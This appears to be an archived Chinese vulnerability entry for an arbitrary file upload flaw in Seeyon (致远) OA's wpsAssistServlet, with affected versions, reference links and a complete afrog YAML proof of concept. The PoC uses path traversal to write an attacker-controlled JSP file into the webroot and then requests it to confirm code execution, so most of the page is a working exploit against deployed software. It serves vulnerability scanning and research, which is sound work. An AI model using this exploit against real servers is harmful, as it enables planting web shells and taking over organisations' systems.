---
title: 'seeyon-wps-assist-servlet-upload: 致远OA wpsAssistServlet 文件上传'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: 致远OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-wps-assist-servlet-upload.yaml
biupoc_url: https://poc.biu.life/ti/aanMumBrtkbwMUjq5aQF1-w4CLBjWBRGMEdj1jPT0268wmxSw8IcDo0q7GabMewtdhW0n2UcPTs3Zj4qKB6qGCYJ4U9aWkImBuiePd-sf14eoOXjcbUkl1dJ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-wpsAssistServlet-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://szczecin.github.io/2023/11/08/Upload-Seeyon/
- https://bbs.huaweicloud.com/blogs/403462
- https://www.cnblogs.com/pursue-security/p/17677130.html
- https://developer.aliyun.com/article/1260378
- https://cloud.tencent.com/developer/article/2437262
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%AF%BC%E8%87%B4RCE(CVE-2025-34040).md
- https://avd.aliyun.com/detail?id=AVD-2022-1395692
- https://www.exploit-db.com/exploits/52490
- https://zone.ci/aliyun/ali_highrisk/11156.html
---

# seeyon-wps-assist-servlet-upload: 致远OA wpsAssistServlet 文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aanMumBrtkbwMUjq5aQF1-w4CLBjWBRGMEdj1jPT0268wmxSw8IcDo0q7GabMewtdhW0n2UcPTs3Zj4qKB6qGCYJ4U9aWkImBuiePd-sf14eoOXjcbUkl1dJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：致远OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致远OA A6、A8、A8N (V8.0SP2，V8.1，V8.1SP1)致远OA G6、G6N (V8.1、V8.1SP1)app="致远互联-OA" && title="V8.0SP2"

## PoC

```yaml
id: seeyon-wps-assist-servlet-upload

info:
  name: 致远OA wpsAssistServlet 文件上传
  author: 123456
  severity: high
  verified: true
  description: |
    致远OA A6、A8、A8N (V8.0SP2，V8.1，V8.1SP1)
    致远OA G6、G6N (V8.1、V8.1SP1)
    app="致远互联-OA" && title="V8.0SP2"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20wpsAssistServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html

set:
  rfilename: randomLowercase(12)
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
  md5str: md5(rfilename)
  rboundary: randomLowercase(8)
rules:  
  r0:
    request:
      method: POST
      path: /seeyon/wpsAssistServlet?flag=save&realFileType=../../../../ApacheJetspeed/webapps/ROOT/{{rfilename}}.jsp&fileId=2
      headers:
        Content-Type: "multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}"
      body: "--WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"upload\"; filename=\"123.xls\"\r\nContent-Type: application/vnd.ms-excel\r\n\r\n<% out.println(\"{{md5str}}\");%>\r\n--WebKitFormBoundary{{rboundary}}--\r\n\r\n"
    expression: response.status == 200 && response.body.bcontains(b'"code":') && response.body.bcontains(b'"data":') && response.body.bcontains(b'"officeTransResultFlag":') && response.body.bcontains(b'true')
  r1:
    request:
      method: GET
      path: /{{rfilename}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(md5str))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_seeyon-wps-assist-servlet-upload-致远oa-wpsassistservlet-文件上传.yaml`](../../pocs/2025/2025_seeyon-wps-assist-servlet-upload-致远oa-wpsassistservlet-文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-wps-assist-servlet-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-wpsAssistServlet-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://szczecin.github.io/2023/11/08/Upload-Seeyon/
- https://bbs.huaweicloud.com/blogs/403462
- https://www.cnblogs.com/pursue-security/p/17677130.html
- https://developer.aliyun.com/article/1260378
- https://cloud.tencent.com/developer/article/2437262
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%AF%BC%E8%87%B4RCE(CVE-2025-34040).md
- https://avd.aliyun.com/detail?id=AVD-2022-1395692
- https://www.exploit-db.com/exploits/52490
- https://zone.ci/aliyun/ali_highrisk/11156.html
